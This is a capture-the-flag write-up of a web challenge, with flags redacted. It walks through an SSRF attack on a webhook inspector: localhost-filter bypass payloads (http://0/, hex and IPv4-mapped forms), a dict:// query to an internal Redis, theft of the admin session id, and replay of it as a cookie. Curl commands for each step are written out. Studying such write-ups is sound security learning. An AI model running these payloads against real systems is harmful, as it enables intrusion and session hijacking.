---
title: "Distinct"
summary: "A webhook inspector exposes an SSRF with an incomplete anti-localhost filter; the dict:// scheme reaches an unauthenticated internal Redis, which gives up the administrator's sid."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> Hookline is a webhook inspector. Point it at an endpoint and it **sends a server-side request** so you can see exactly what that endpoint returns, headers and body.

The description is an explicit **SSRF**, with the full response returned. The challenge is "hard": there is an anti-SSRF filter to bypass.

## Recon

- Stack: **PHP 8.2**, session cookie `sid=guest_...`.
- The front-end (`/static/app.js`) posts a `{url}` JSON to **`/fetch.php`**; the response is `{ ok, status, bytes, body }`.
- There is an **`/admin.php`**: "This console is restricted to the workspace owner's session."

## Exploitation

### 1. Bypassing the SSRF filter

The classic localhost representations are blocked (`127.0.0.1`, `localhost`, `::1`, `127.1`, `2130706433`, `0.0.0.0`). The filter resolves and compares the IP against private ranges, but misses some **"distinct" forms** of the address (hence the challenge name):

```
http://0/            -> 0.0.0.0 => 127.0.0.1
http://0x7f000001/   -> hex of 127.0.0.1
http://[::ffff:127.0.0.1]/   -> IPv4-mapped IPv6
```

```bash
curl -s -X POST "$BASE/fetch.php" -H 'Content-Type: application/json' \
  --data-raw '{"url":"http://0/admin.php"}'
# ok=True status=200  => we reach admin.php locally
```

But `admin.php` is still guarded by **session**, not by IP: reaching localhost is not enough.

### 2. Pivot to internal services

```
file://   -> blocked
gopher:// -> blocked
dict://   -> ALLOWED
```

`dict://` lets us send commands to an internal TCP service:

```bash
--data-raw '{"url":"dict://0:6379/info"}'
# => redis_version:8.0.2  — a Redis runs on 127.0.0.1:6379
```

### 3. Redis SSRF: stealing the owner session

Sessions are stored in Redis. We enumerate through `dict://`:

```bash
r(){ curl -s -X POST "$BASE/fetch.php" -H 'Content-Type: application/json' \
       --data-raw "{\"url\":\"dict://0:6379/$1\"}"; }

r "keys:*"           # => "adminsession"
r "get:adminsession" # => "adm_f2...e" (the workspace owner's sid)
```

### 4. Session hijack

`admin.php` simply compares the `sid` cookie against the `adminsession` value. Presenting that sid is enough:

```bash
curl -s -b "sid=adm_f2...e" "$BASE/admin.php"
```

```
Workspace administration — Signed in as the workspace owner.
Root signing key:
WEBVERSE{REDACTED}
```

## Recap

**Chain:** SSRF on `/fetch.php` → localhost filter bypass (`http://0/`, hex, IPv4-mapped) → allowed `dict://` scheme → unauthenticated internal Redis → `GET adminsession` yields the owner sid → `sid` cookie replayed on `/admin.php` → flag.
